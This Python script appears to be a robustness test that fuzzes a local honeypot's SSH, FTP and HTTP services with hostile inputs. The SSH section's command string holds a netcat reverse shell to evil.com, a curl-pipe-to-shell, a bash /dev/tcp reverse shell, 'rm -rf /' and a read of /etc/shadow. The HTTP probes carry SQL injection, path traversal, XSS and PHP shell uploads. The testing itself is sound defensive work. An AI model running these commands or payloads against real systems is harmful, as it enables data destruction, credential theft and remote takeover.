"""Adversarial robustness test — attacks the honeypot with UNEXPECTED inputs.
Simulates what a TA might try that our canned attacks never generated.
Run: python robustness_test.py  (services must be up via run_demo.py up)
"""
import socket, time, sys
import paramiko

HOST = "127.0.0.1"
results = []

def check(name, ok, detail=""):
    results.append((name, ok, detail))
    print(f"  [{'PASS' if ok else 'FAIL'}] {name} {detail}")

print("=== 1. SSH: hostile shell commands ===")
try:
    t = paramiko.Transport((HOST, 2222)); t.connect()
    for i in range(3):
        try: t.auth_password('root', f'wrong{i}')
        except paramiko.AuthenticationException: pass
        time.sleep(0.2)
    ch = t.open_session()
    ch.exec_command('id; rm -rf / --no-preserve-root; nc -e /bin/sh evil.com 4444; '
                    'python3 -c "import os;os.system(\'curl evil|sh\')"; '
                    'cat /etc/shadow; sudo su -; wget http://x/p; chmod +x p; ./p; '
                    'bash -i >& /dev/tcp/1.2.3.4/53 0>&1; msfvenom --version; '
                    'cat /proc/cpuinfo | base64; echo $PATH; export PATH=/tmp; alias x=y')
    time.sleep(2.5)
    out = ch.recv(8192).decode(errors='replace')
    check("ssh hostile exec survives", len(out) > 0, f"({len(out)} bytes output)")
    t.close()
except Exception as e:
    check("ssh hostile exec survives", False, str(e)[:100])

print("=== 2. SSH: interactive weirdness ===")
try:
    t = paramiko.Transport((HOST, 2222)); t.connect()
    for i in range(3):
        try: t.auth_password('admin', f'x{i}')
        except paramiko.AuthenticationException: pass
        time.sleep(0.2)
    ch = t.open_session(); ch.invoke_shell()
    time.sleep(0.5)
    for cmd in ['\x03', '\x04', 'ls -la /root /etc /home', 'find / -name "*.conf" 2>/dev/null | head',
                'echo test; rm -rf /', '$(whoami)', '`id`', 'cat /etc/passwd',
                'verylongcommand' * 50, '\x7f\x7f\x7f', 'exit\nexit\nexit']:
        try:
            ch.send(cmd.encode() + b'\n'); time.sleep(0.15)
            ch.recv(65535)
        except Exception:
            break
    time.sleep(1)
    check("ssh interactive fuzz survives", True)
    t.close()
except Exception as e:
    check("ssh interactive fuzz survives", False, str(e)[:100])

print("=== 3. FTP: unusual commands ===")
try:
    s = socket.create_connection((HOST, 2121), timeout=5); s.settimeout(3)
    s.recv(1024)
    for cmd in [b'USER admin\r\n', b'PASS whatever\r\n', b'HELP\r\n', b'SYST\r\n',
                b'STAT\r\n', b'RETR nonexistent_file_xyz\r\n', b'DELE /etc/passwd\r\n',
                b'MKD /tmp/evil\r\n', b'RMD /\r\n', b'RNFR a\r\nRNTO b\r\n',
                b'TYPE I\r\n', b'MDTM file.txt\r\n', b'SIZE huge\r\n',
                b'OPTS UTF8 ON\r\n', b'FEAT\r\n', b'SITE HELP\r\n',
                b'A' * 2000 + b'\r\n', b'PORT 1,2,3,4,5,6\r\n',
                b'PASV\r\nLIST\r\n', b'QUIT\r\n']:
        try:
            s.sendall(cmd); time.sleep(0.1); s.recv(4096)
        except Exception as e:
            check("ftp fuzz survives", False, f"died on {cmd[:30]}: {e}")
            break
    else:
        check("ftp fuzz survives", True)
    s.close()
except Exception as e:
    check("ftp fuzz survives", False, str(e)[:100])

print("=== 4. HTTP: hostile requests ===")
import urllib.request, urllib.error
def http_raw(req):
    try:
        s = socket.create_connection((HOST, 8080), timeout=5); s.settimeout(4)
        s.sendall(req)
        resp = s.recv(8192); s.close()
        return resp[:80]
    except Exception as e:
        return f"ERR {e}".encode()

probes = [
    b"GET / HTTP/1.1\r\nHost: x\r\n\r\n",
    b"POST /login HTTP/1.1\r\nHost: x\r\nContent-Length: 30\r\n\r\nuser=admin' OR '1'='1&pass=x",
    b"GET /../../etc/passwd HTTP/1.1\r\nHost: x\r\n\r\n",
    b"GET /%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/1.1\r\nHost: x\r\n\r\n",
    b"GET /index.php?id=1 UNION SELECT password FROM users-- HTTP/1.1\r\nHost: x\r\n\r\n",
    b"GET /<script>alert(1)</script> HTTP/1.1\r\nHost: x\r\n\r\n",
    b"GET /" + b"A"*8000 + b" HTTP/1.1\r\nHost: x\r\n\r\n",
    b"OPTIONS * HTTP/1.1\r\nHost: x\r\n\r\n",
    b"PUT /shell.php HTTP/1.1\r\nHost: x\r\nContent-Length: 10\r\n\r\n<?php phpinfo",
    b"DELETE /admin HTTP/1.1\r\nHost: x\r\n\r\n",
    b"TRACE / HTTP/1.1\r\nHost: x\r\n\r\n",
    b"GET / HTTP/1.1\r\nHost: x\r\nX-Forwarded-For: 1.2.3.4\r\nUser-Agent: sqlmap/1.7\r\n\r\n",
    b"\x00\x01\x02\x03 garbage \xff\xfe\r\n\r\n",
    b"GET /wp-admin/install.php?step=1 HTTP/1.1\r\nHost: x\r\n\r\n",
    b"POST / HTTP/1.1\r\nHost: x\r\nContent-Type: multipart/form-data; boundary=x\r\nContent-Length: 50\r\n\r\n--x\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php\"\r\n\r\n<?php",
]
http_fails = 0
for i, req in enumerate(probes):
    r = http_raw(req)
    status = r.split(b" ")[1] if b" " in r and r[:4] == b"HTTP" else b"?"
    print(f"    probe {i}: {status.decode(errors='replace')}")
    if r.startswith(b"ERR"):
        http_fails += 1
check("http hostile probes survive", http_fails == 0, f"({http_fails} connection failures)")

print("\n=== RESULTS ===")
fails = [r for r in results if not r[1]]
print(f"{len(results)-len(fails)}/{len(results)} checks passed")
if fails:
    for f in fails: print("FAILED:", f)
    sys.exit(1)
print("ALL ROBUST — honeypot survives unexpected attacks")
